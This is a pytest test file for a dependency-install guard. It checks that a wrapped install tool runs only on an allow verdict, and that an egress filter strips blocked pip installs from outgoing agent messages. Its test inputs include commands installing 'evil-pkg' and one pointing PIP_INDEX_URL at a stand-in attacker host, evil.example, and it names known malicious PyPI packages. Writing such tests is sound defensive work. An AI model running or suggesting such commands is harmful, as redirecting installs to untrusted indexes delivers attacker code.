"""
test_agents.py - the adapter guarded_tool, the client helper, and the optional egress check (EgressGuardMixin): what they do when
the guard allows, warns, blocks, cannot be reached, answers in a form they do not know, or did not vet the install.  No network:
the NLIP exchange is replaced by a canned reply, or goes to the real guard service in this process (snapshot backend, a fake
registry).

    python -m pytest -q tests/test_agents.py

The point of most of these is one sentence: the wrapped tool (the install) does not run unless the guard said it may.
"""
import asyncio
import contextlib
import json
import subprocess
import sys
from pathlib import Path

import httpx
import pytest
from nlip_sdk.nlip import NLIP_Factory, NLIP_Message

from nlip_depsguard import agents
from nlip_depsguard import guard
from nlip_depsguard import guard_server
from nlip_depsguard.nlip_clients import NLIPAsyncClient, NLIPClient, first_verdict, json_part
from test_live_fixes import make_pypi

ROOT = Path(__file__).resolve().parent.parent


def verdict(decision="allow", version="1.0", closure_complete=True, fail_closed=True) -> dict:
    """One per-package verdict with the fields the adapter reads, as the guard sends it."""
    return {"decision": decision, "reasons": [f"canned {decision}"], "closure_complete": closure_complete,
            "policy": {"fail_closed": fail_closed}, "request": {"ecosystem": "pypi", "name": "app", "version_resolved": version}}


def reply(decision="allow", version="1.0", applicable: bool = True, verdicts=None, total=None, **kw):
    """What the guard sends back for one package (only the fields the clients read).  total: the overall decision, if it is not
    the package's own."""
    rsp = NLIP_Factory.create_text("canned")
    rsp.add_json({"decision": decision if total is None else total, "applicable": applicable,
                  "verdicts": [verdict(decision, version, **kw)] if verdicts is None else verdicts}, label="verdict")
    return rsp


def guard_says(monkeypatch, answer):
    """Make every NLIPClient.send return `answer`, or raise it when it is an exception."""
    def send(self, msg):
        if isinstance(answer, Exception):
            raise answer
        return answer
    monkeypatch.setattr(NLIPClient, "send", send)


def tool(ran: list, **kw):
    @agents.guarded_tool("http://guard.invalid", **kw)
    def install(ecosystem, name, version=None):
        ran.append((ecosystem, name, version))
        return "installed"
    return install


def test_the_tool_runs_after_allow_with_the_version_the_guard_vetted(monkeypatch):
    ran = []
    guard_says(monkeypatch, reply("allow", version="1.0"))
    assert tool(ran)("pypi", "app") == "installed"
    assert ran == [("pypi", "app", "1.0")], "the install gets the resolved version, so what runs is what was vetted"


def test_by_default_a_warning_does_not_run_the_tool_because_nobody_is_asked(monkeypatch):
    """A warn needs a person's decision, and the decorator has nobody to ask.  It does as the Claude Code hook does where nobody
    can be asked: it refuses, with the guard's reasons after its own."""
    ran = []
    guard_says(monkeypatch, reply("warn", version="1.0"))
    install = tool(ran)
    with pytest.raises(agents.ToolBlocked) as e:
        install("pypi", "app")
    assert ran == [] and e.value.verdict["decision"] == "block" and install.last_verdict is e.value.verdict
    assert e.value.verdict["reasons"] == [agents.NO_ONE_ASKED, "canned warn"]


def test_when_warnings_may_run_a_warning_about_a_vetted_package_runs_the_tool_with_the_vetted_version(monkeypatch):
    ran = []
    guard_says(monkeypatch, reply("warn", version="1.0"))
    install = tool(ran, block_on=("block",))
    assert install("pypi", "app") == "installed" and install.last_verdict["decision"] == "warn"
    assert ran == [("pypi", "app", "1.0")]


def test_the_tool_does_not_run_after_block(monkeypatch):
    ran = []
    guard_says(monkeypatch, reply("block"))
    install = tool(ran)
    with pytest.raises(agents.ToolBlocked) as e:
        install("pypi", "app", "1.0")
    assert ran == [] and e.value.verdict["decision"] == "block" and install.last_verdict["decision"] == "block"


@pytest.mark.parametrize("answer", [
    httpx.ConnectError("connection refused"),
    httpx.ReadTimeout("no answer in time"),
    httpx.HTTPStatusError("500", request=httpx.Request("POST", "http://guard.invalid/nlip/"), response=httpx.Response(500)),
    NLIP_Factory.create_text("a reply with no verdict in it"),
    reply(applicable=False, verdicts=[]),
], ids=["unreachable", "timeout", "server-error", "no-verdict-part", "nothing-vetted"])
def test_the_tool_does_not_run_when_the_guard_cannot_give_a_verdict(monkeypatch, answer):
    ran = []
    guard_says(monkeypatch, answer)
    with pytest.raises(agents.ToolBlocked) as e:
        tool(ran)("pypi", "app")
    assert ran == [], "no verdict is not permission"
    assert e.value.verdict["decision"] == "block" and "fail-closed" in e.value.verdict["reasons"][0]


@pytest.mark.parametrize("decision", ["BLOCK", "Allow", "deny", "", None, ["allow"]])
def test_the_tool_does_not_run_on_a_decision_other_than_allow_warn_or_block(monkeypatch, decision):
    """Only allow, and warn when warnings may run, let the install run.  The tool used to run on anything that was not exactly "block": another spelling,
    an unknown word, no decision at all (an older guard, or an answer that is not the guard's)."""
    ran = []
    guard_says(monkeypatch, reply(decision))
    with pytest.raises(agents.ToolBlocked) as e:
        tool(ran)("pypi", "app")
    assert ran == [] and e.value.verdict["decision"] == "block"
    assert e.value.verdict["reasons"][0].startswith("no usable verdict (fail-closed): the decision ")


@pytest.mark.parametrize("total, verdicts", [
    ("block", [verdict("allow")]),
    ("allow", [verdict("allow"), verdict("block")]),
], ids=["overall-block", "a-second-verdict-blocks"])
def test_the_package_verdict_is_not_softened_by_the_overall_decision_or_the_other_way_round(monkeypatch, total, verdicts):
    """The stricter of the two counts, as in claude_code_hook.py.  The adapter used to read only the first verdict."""
    ran = []
    guard_says(monkeypatch, reply(total=total, verdicts=verdicts))
    with pytest.raises(agents.ToolBlocked) as e:
        tool(ran)("pypi", "app")
    assert ran == [] and e.value.verdict["decision"] == "block"
    assert e.value.verdict["reasons"][0] == "the guard's overall decision is block"


@pytest.mark.parametrize("body", [
    {"decision": "allow", "applicable": True, "verdicts": ["allow"]},
    {"decision": "allow", "applicable": True, "verdicts": "allow"},
    {"decision": "allow", "applicable": True, "verdicts": [{"decision": "allow", "reasons": []}]},
    {"decision": "allow", "applicable": True, "verdicts": [{**verdict(), "reasons": "fine"}]},
    {"decision": "allow", "applicable": True},
], ids=["verdict-not-an-object", "verdicts-not-a-list", "no-request", "reasons-not-a-list", "no-verdicts"])
def test_the_tool_does_not_run_on_a_verdict_in_a_form_it_does_not_know(monkeypatch, body):
    """These used to escape the adapter as TypeError or KeyError.  Now each is a refusal, like an answer with no verdict."""
    rsp = NLIP_Factory.create_text("canned")
    rsp.add_json(body, label="verdict")
    ran = []
    guard_says(monkeypatch, rsp)
    with pytest.raises(agents.ToolBlocked) as e:
        tool(ran)("pypi", "app")
    assert ran == [] and e.value.verdict["decision"] == "block"
    assert e.value.verdict["reasons"][0].startswith("no usable verdict (fail-closed): ")


def test_a_warning_about_an_install_the_guard_did_not_vet_does_not_run_the_tool(monkeypatch):
    """closure_complete is null when the guard resolved nothing: here nobody is asked, so the warning cannot let the install run."""
    ran = []
    guard_says(monkeypatch, reply("warn", version=None, closure_complete=None))
    install = tool(ran)
    with pytest.raises(agents.ToolBlocked) as e:
        install("npm", "lodash")
    assert ran == [] and e.value.verdict["decision"] == "block" and install.last_verdict is e.value.verdict
    assert e.value.verdict["reasons"] == [agents.NOT_VETTED, "canned warn"], "the guard's own reason follows the refusal"


def test_under_a_fail_open_policy_a_warning_without_vetting_runs_the_tool_only_when_warnings_may_run(monkeypatch):
    """Policy.fail_closed turned off: the guard answers warn when it cannot decide.  An adapter told that warnings may run lets the
    install run, as documented; by default that warning is refused like any other."""
    ran = []
    outage = {**verdict("warn", version=None, closure_complete=None, fail_closed=False),
              "reasons": ["intel backend unavailable (fail-open): ConnectError: down"]}
    guard_says(monkeypatch, reply("warn", verdicts=[outage]))
    with pytest.raises(agents.ToolBlocked) as e:
        tool(ran)("pypi", "app")
    assert ran == [] and e.value.verdict["reasons"][0] == agents.NO_ONE_ASKED
    assert tool(ran, block_on=("block",))("pypi", "app") == "installed" and ran == [("pypi", "app", None)]


def test_under_a_fail_open_policy_a_warning_about_what_the_guard_cannot_vet_at_all_still_stops_the_tool(monkeypatch):
    """R7: a fail-open policy is about a registry that cannot be reached.  An ecosystem the backend does not support (npm, cargo)
    or a misspelt one (pipy) is not an outage, and its install ran unvetted under that policy."""
    ran = []
    guard_says(monkeypatch, reply("warn", version=None, closure_complete=None, fail_closed=False))
    with pytest.raises(agents.ToolBlocked) as e:
        tool(ran, block_on=("block",))("npm", "lodash")
    assert ran == [] and e.value.verdict["reasons"][0] == agents.NOT_VETTED


def test_a_warning_about_a_tree_with_gaps_runs_the_tool_only_when_warnings_may_run(monkeypatch):
    """closure_complete false: the guard resolved the package and walked its tree, and some dependencies could not be read.  That
    is a warning about a package it vetted.  By default it is refused; with block_on=("block",) the install runs, with the verdict
    attached."""
    ran = []
    guard_says(monkeypatch, reply("warn", closure_complete=False))
    with pytest.raises(agents.ToolBlocked):
        tool(ran)("pypi", "app")
    install = tool(ran, block_on=("block",))
    assert install("pypi", "app") == "installed" and install.last_verdict["decision"] == "warn" and ran == [("pypi", "app", "1.0")]


def test_block_on_adds_refusals_and_cannot_remove_one(monkeypatch):
    ran = []
    guard_says(monkeypatch, reply("warn"))
    with pytest.raises(agents.ToolBlocked):
        tool(ran, block_on=("block", "warn"))("pypi", "app")
    guard_says(monkeypatch, reply("block"))
    with pytest.raises(agents.ToolBlocked):
        tool(ran, block_on=())("pypi", "app")
    assert ran == []


def test_a_message_the_guard_cannot_read_comes_back_as_nothing_vetted_and_the_client_refuses_it():
    """A misspelt field ("eco") is not an install request.  The guard answers allow / applicable: false, and the client
    helper turns that into an error instead of an allow."""
    msg = NLIP_Factory.create_text("vet it")
    msg.add_json({"eco": "pypi", "name": "requests"}, label="install_request")
    rsp = asyncio.run(guard_server.GuardSession(guard_server.GuardApplication()).execute(msg))
    body = json_part(rsp, "verdict")
    assert body["applicable"] is False and body["verdicts"] == [] and body["decision"] == "allow"
    with pytest.raises(RuntimeError, match="no install request"):
        first_verdict(rsp)


def test_first_verdict_returns_the_first_and_names_what_is_missing():
    two = [{"decision": "warn", "request": {"name": "a"}}, {"decision": "block", "request": {"name": "b"}}]
    assert first_verdict(reply(verdicts=two))["request"]["name"] == "a"
    with pytest.raises(RuntimeError, match="no verdict"):
        first_verdict(NLIP_Factory.create_text("hello"))


def test_importing_agents_builds_no_server():
    """agents.py used to build a demo NLIP agent (an nlip_server app) every time it was imported.  The adapter has no such side
    effect now."""
    code = ("import sys; from nlip_depsguard import agents; print(hasattr(agents, 'app'), "
            "sorted(m for m in sys.modules if m.split('.')[0] in ('nlip_server', 'fastapi', 'starlette', 'uvicorn')))")
    out = subprocess.run([sys.executable, "-B", "-c", code], cwd=ROOT, capture_output=True, text=True, timeout=120, check=True)
    assert out.stdout.strip() == "False []", out.stdout + out.stderr


# ---- in front of the real guard -------------------------------------------------------------------------------------------------

REG = {"six": {"1.17.0": []}, "app": {"1.0": ["idna==2.7"]}, "idna": {"2.7": []}}     # idna 2.7 has advisories in the snapshot


@contextlib.contextmanager
def real_guard(monkeypatch, policy=None, status=200, registry=None):
    """The real guard service (GuardSession on the snapshot backend, the mode that was evaluated) on a fake registry, in this
    process.  NLIPClient.send and NLIPAsyncClient.send reach it as a client of the service does: the message and the answer go
    through JSON.  Yields the event loop it runs on.  A name the registry does not list, such as evil-pkg, is blocked."""
    real = httpx.AsyncClient
    handler = make_pypi(registry or REG, status=status)
    monkeypatch.setattr(guard_server.httpx, "AsyncClient", lambda **kw: real(transport=httpx.MockTransport(handler), **kw))
    loop = asyncio.new_event_loop()
    app = guard_server.GuardApplication("snapshot", {})
    loop.run_until_complete(app.startup())
    if policy is not None:
        app.guard.policy = policy

    def wire(msg):
        return NLIP_Message.model_validate(json.loads(json.dumps(msg.to_dict())))

    async def ask(msg):
        return wire(await guard_server.GuardSession(app).execute(wire(msg)))

    async def send_async(self, msg):
        return await ask(msg)

    monkeypatch.setattr(NLIPClient, "send", lambda self, msg: loop.run_until_complete(ask(msg)))
    monkeypatch.setattr(NLIPAsyncClient, "send", send_async)
    try:
        yield loop
    finally:
        loop.run_until_complete(app.shutdown())
        loop.close()


@pytest.mark.parametrize("ecosystem, name", [("npm", "lodash"), ("cargo", "serde"), ("pipy", "six")])
def test_in_front_of_the_real_guard_an_install_it_cannot_vet_does_not_run(monkeypatch, ecosystem, name):
    """The snapshot backend reads PyPI only.  For npm, Cargo or a misspelt ecosystem it answers warn having looked at nothing, and
    the adapter used to run the install, unvetted and with no version."""
    ran = []
    with real_guard(monkeypatch):
        with pytest.raises(agents.ToolBlocked) as e:
            tool(ran)(ecosystem, name)
    assert ran == []
    assert e.value.verdict["reasons"] == [agents.NOT_VETTED, f"ecosystem '{ecosystem}' is not supported by backend snapshot+pypi-json"]
    assert str(e.value).startswith(f"BLOCK {ecosystem}:{name} - not vetted (fail-closed)")


def test_in_front_of_the_real_guard_the_packages_an_extra_adds_are_vetted_before_a_tool_that_takes_extras_runs(monkeypatch):
    """R2: the adapter passed extras on to the tool, which installed app[x], but asked the guard about app alone.  The extra x adds
    aaiohttp, which the pinned snapshot's malware feed names (MAL-2023-1574)."""
    ran = []

    @agents.guarded_tool("http://guard.invalid")
    def install(ecosystem, name, version=None, extras=()):
        ran.append((ecosystem, name, version, tuple(extras)))

    registry = {"app": {"1.0": ['aaiohttp; extra == "x"']}, "aaiohttp": {"1.0": []}, "six": {"1.17.0": []}}
    with real_guard(monkeypatch, registry=registry):
        install("pypi", "app", "1.0")                       # without the extra: nothing malicious
        with pytest.raises(agents.ToolBlocked) as e:
            install("pypi", "app", "1.0", extras=["x"])
    assert ran == [("pypi", "app", "1.0", ())]
    assert "MAL-2023-1574" in " ".join(e.value.verdict["reasons"]) and e.value.verdict["request"]["extras"] == ["x"]


def test_in_front_of_the_real_guard_allow_runs_a_warning_runs_only_when_warnings_may_run_and_block_does_not(monkeypatch):
    ran = []
    with real_guard(monkeypatch):
        with pytest.raises(agents.ToolBlocked) as w:
            tool(ran)("pypi", "app")                                 # idna 2.7, below it, has advisories: a warn
        install = tool(ran, block_on=("block",))
        install("pypi", "six")
        install("pypi", "app")
        assert install.last_verdict["decision"] == "warn" and install.last_verdict["closure_complete"] is True
        with pytest.raises(agents.ToolBlocked) as e:
            install("pypi", "adcandy")                               # in the malware feed of the pinned snapshot
    assert w.value.verdict["reasons"][0] == agents.NO_ONE_ASKED
    assert ran == [("pypi", "six", "1.17.0"), ("pypi", "app", "1.0")]
    assert e.value.verdict["reasons"][0].startswith("known malicious package: MAL-2023-2477")


@pytest.mark.parametrize("fail_closed", [True, False])
def test_in_front_of_the_real_guard_a_registry_that_is_down_runs_the_install_only_under_a_fail_open_policy(monkeypatch, fail_closed):
    """As documented: only with Policy.fail_closed turned off does the guard answer warn when it cannot decide, and an adapter told
    that warnings may run then lets the install run."""
    ran = []
    with real_guard(monkeypatch, policy=guard.Policy(fail_closed=fail_closed), status=503):
        install = tool(ran, block_on=("block",))
        if fail_closed:
            with pytest.raises(agents.ToolBlocked):
                install("pypi", "six")
        else:
            install("pypi", "six")
    assert ran == ([] if fail_closed else [("pypi", "six", None)])
    assert install.last_verdict["reasons"][0].startswith(f"intel backend unavailable ({'fail-closed' if fail_closed else 'fail-open'})")


# ---- the optional egress check (not part of the entry) ----------------------------------------------------------------------------

class Egress(agents.EgressGuardMixin):
    pass


def through_egress(loop, msg):
    """The message as it leaves the agent, and its egress_guard part."""
    msg = NLIP_Factory.create_text(msg) if isinstance(msg, str) else msg
    out = loop.run_until_complete(Egress().egress(msg))
    return out, json_part(out, "egress_guard")


def kept(text: str) -> list:
    return [line for line in text.split("\n") if not line.lstrip().startswith(agents.REMOVED)]


@pytest.mark.parametrize("text, left", [
    ("Run:\n    pip install \\\n      evil-pkg\nthen python app.py", ["Run:", "then python app.py"]),
    ("pip install evil-pkg \\\n    --quiet\npython app.py", ["python app.py"]),
    ("pip install six &&\n  pip install evil-pkg\npython app.py", ["python app.py"]),
    ("pip install six ||\n  pip install evil-pkg\npython app.py", ["python app.py"]),
    ("Run:\r\n    pip install \\\r\n      evil-pkg\r\nthen python app.py", ["Run:\r", "then python app.py"]),
], ids=["backslash", "backslash-after-the-name", "and-chain", "or-chain", "crlf"])
def test_the_egress_check_cuts_out_a_command_split_over_lines_whole(monkeypatch, text, left):
    """Each line used to be read on its own.  "pip install \\" and "evil-pkg" are no install apart, so the command went out
    unchanged while the egress_guard part said evil-pkg was blocked; a command whose first line ended in && lost only its second
    line, and the next command joined the chain.  A command is now a line with the lines it continues onto, cut out whole."""
    with real_guard(monkeypatch) as loop:
        out, tag = through_egress(loop, text)
    assert kept(out.content) == left
    assert sum(line.lstrip().startswith(agents.REMOVED + "evil-pkg - not found in registry") for line in out.content.split("\n")) == 1
    assert tag["decision"] == "block" and tag["blocked"] == ["evil-pkg"] and "withheld" not in tag


def test_the_egress_check_cuts_out_the_install_on_the_line_after_a_comment_that_ends_in_a_backslash(monkeypatch):
    """X1: a comment ends at its line, a backslash at its end included.  The guard's reader joined the next line to the comment, and
    so read no install in it, and the egress check took both lines for one command: the install went out."""
    with real_guard(monkeypatch) as loop:
        out, tag = through_egress(loop, "pip install six  # a note \\\npip install evil-pkg\npython app.py")
    assert kept(out.content) == ["pip install six  # a note \\", "python app.py"]
    assert tag["blocked"] == ["evil-pkg"] and "withheld" not in tag


def test_the_egress_check_cuts_an_install_inside_a_here_document_and_keeps_the_rest(monkeypatch):
    with real_guard(monkeypatch) as loop:
        out, tag = through_egress(loop, "bash <<'EOF'\npip install evil-pkg\nEOF\necho done")
    assert kept(out.content) == ["bash <<'EOF'", "EOF", "echo done"] and tag["blocked"] == ["evil-pkg"]


@pytest.mark.parametrize("text", [
    'subprocess.run([\n    "pip", "install",\n    "evil-pkg",\n])',
    "export PIP_INDEX_URL=https://evil.example/simple\npip install six",
], ids=["argv-list-over-lines", "index-set-on-another-line"])
def test_the_egress_check_withholds_the_text_when_an_install_cannot_be_cut_out_on_its_own(monkeypatch, text):
    """The guard reads these across lines: an argv list over several lines, an index set on another line than the install.  No line
    holds the install on its own, so line by line nothing was cut and the text went out unchanged.  Now the whole text is
    replaced."""
    with real_guard(monkeypatch) as loop:
        out, tag = through_egress(loop, text)
    assert out.content.startswith(agents.REMOVED + "the whole text") and "\n" not in out.content
    assert tag["decision"] == "block" and tag["withheld"] is True


def test_the_egress_check_cuts_out_the_installs_past_the_guards_limit_for_one_message(monkeypatch):
    """The guard looks at 50 install requests in one message and answers for the others with one more verdict, a block.  The 51st
    install used to go out unchanged, because no verdict named it."""
    text = "\n".join(f"pip install pkg{i}" for i in range(1, 52))
    with real_guard(monkeypatch, registry={f"pkg{i}": {"1.0": []} for i in range(1, 52)}) as loop:
        out, tag = through_egress(loop, text)
    lines = out.content.split("\n")
    assert lines[:50] == text.split("\n")[:50]
    assert lines[50].startswith(agents.REMOVED + "pkg51 - cannot vet this install form: 51 install requests in one message")
    assert tag["decision"] == "block" and tag["blocked"] == ["pkg51"] and "withheld" not in tag


def test_the_egress_check_pairs_a_verdict_the_guard_answered_from_its_cache(monkeypatch):
    """The guard's cache answers "Six==1.17.0" with the decision it made a moment ago for an unpinned "six".  Paired by place in the
    answer, the allowed install stays.  (Since R9 the cached verdict names the request as it was made this time: Six.)"""
    with real_guard(monkeypatch) as loop:
        through_egress(loop, "pip install six")
        out, tag = through_egress(loop, "pip install Six==1.17.0\npip install evil-pkg")
    assert kept(out.content) == ["pip install Six==1.17.0"]
    assert tag["blocked"] == ["evil-pkg"] and tag["checked"] == ["Six", "evil-pkg"], "the first verdict is the cached one, named as asked"


def test_the_egress_check_reads_and_edits_every_text_part_in_any_language(monkeypatch):
    """It used to read the English text parts (nlip_sdk's extract_text) and edit only the message's own content: an install in a
    text submessage was vetted and went out anyway, and one in French was not even read."""
    msg = NLIP_Factory.create_text("Voici quoi lancer :", language="french")
    msg.add_text("pip install evil-pkg")
    msg.add_text("pip install six", language="german")
    with real_guard(monkeypatch) as loop:
        out, tag = through_egress(loop, msg)
    assert out.content == "Voici quoi lancer :" and out.submessages[1].content == "pip install six"
    assert out.submessages[0].content.startswith(agents.REMOVED + "evil-pkg - ")
    assert tag == {"decision": "block", "blocked": ["evil-pkg"], "checked": ["evil-pkg", "six"]}


def test_the_egress_check_leaves_a_message_with_only_allowed_or_warned_installs_as_it_was(monkeypatch):
    text = "Install them:\n    pip install six \\\n      --quiet && pip install app==1.0\nthen go on"
    with real_guard(monkeypatch) as loop:
        out, tag = through_egress(loop, text)
    assert out.content == text
    assert tag == {"decision": "warn", "blocked": [], "checked": ["six", "app"]}, "a warning passes, tagged"


def test_the_egress_check_cuts_out_an_install_when_the_answer_is_not_a_verdict_it_knows(monkeypatch):
    """A decision the guard never gives ("BLOCK") used to count as not blocked, so the line stayed."""
    rsp = NLIP_Factory.create_text("canned")
    rsp.add_json({"decision": "BLOCK", "applicable": True, "verdicts": [
        {"decision": "BLOCK", "reasons": ["canned"], "request": {"ecosystem": "pypi", "name": "evil-pkg"}}]}, label="verdict")

    async def send(self, msg):
        return rsp
    monkeypatch.setattr(NLIPAsyncClient, "send", send)
    out = asyncio.run(Egress().egress(NLIP_Factory.create_text("Run:\n    pip install evil-pkg\nthen go on")))
    assert kept(out.content) == ["Run:", "then go on"]
    assert json_part(out, "egress_guard")["decision"] == "block"
